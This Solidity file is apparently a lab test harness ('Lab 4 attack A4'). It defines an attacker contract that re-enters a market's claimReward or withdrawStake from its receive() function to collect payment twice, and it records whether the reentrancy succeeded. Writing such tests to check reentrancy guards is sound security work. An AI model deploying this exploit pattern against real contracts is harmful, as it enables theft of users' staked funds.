// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

// Lab 4 attack A4: a verifier contract that re-enters claimReward / withdrawStake from receive().
interface IMarketR {
    function stake(uint256 articleId, uint8 side) external payable;
    function claimReward(uint256 articleId, uint32 roundId) external;
    function withdrawStake(uint256 articleId) external;
}

contract ReentrantVerifier {
    IMarketR public market;
    uint256 public articleId;
    uint32 public roundId;
    uint8 public mode; // 1 = re-enter claimReward, 2 = re-enter withdrawStake
    uint256 public reentryAttempts;
    bool public reentrySucceeded;

    constructor(address market_) {
        market = IMarketR(market_);
    }

    function stake(uint256 id, uint8 side) external payable {
        market.stake{value: msg.value}(id, side);
    }

    function attackClaim(uint256 id, uint32 rid) external {
        articleId = id;
        roundId = rid;
        mode = 1;
        market.claimReward(id, rid);
    }

    function attackWithdraw(uint256 id) external {
        articleId = id;
        mode = 2;
        market.withdrawStake(id);
    }

    receive() external payable {
        if (reentryAttempts > 0) return;
        reentryAttempts++;
        // try to get paid twice; a ReentrancyGuard revert is swallowed so the outer call can finish
        if (mode == 1) {
            try market.claimReward(articleId, roundId) { reentrySucceeded = true; } catch {}
        } else if (mode == 2) {
            try market.withdrawStake(articleId) { reentrySucceeded = true; } catch {}
        }
    }
}
